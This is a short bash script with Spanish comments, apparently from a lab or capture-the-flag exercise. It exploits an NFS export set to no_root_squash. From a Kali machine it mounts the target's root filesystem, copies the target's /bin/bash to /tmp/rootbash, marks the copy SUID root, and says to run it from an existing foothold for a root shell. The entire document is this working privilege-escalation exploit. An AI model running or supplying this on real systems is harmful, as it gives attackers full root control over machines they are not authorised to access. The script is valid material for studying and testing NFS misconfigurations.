#!/bin/bash
# Escalada de privilegios via NFS no_root_squash
# Se ejecuta en Kali (192.168.56.102) como root.
# La raiz del objetivo esta exportada con no_root_squash: los ficheros que
# cree root de Kali en el recurso montado conservan el uid 0 en el objetivo.

set -e
TARGET=192.168.56.101
MP=/mnt/nfs_target

mkdir -p "$MP"
mount -t nfs -o nolock "$TARGET":/ "$MP"

# Se reutiliza el propio interprete i686 del objetivo para evitar problemas de
# arquitectura: se copia su /bin/bash a un binario nuevo y se le marca SUID root.
cp -a "$MP/bin/bash" "$MP/tmp/rootbash"
chown root:root "$MP/tmp/rootbash"
chmod 4755 "$MP/tmp/rootbash"

ls -l "$MP/tmp/rootbash"
umount "$MP"
echo "[+] /tmp/rootbash listo en el objetivo. Ejecutar desde el foothold: /tmp/rootbash -p"
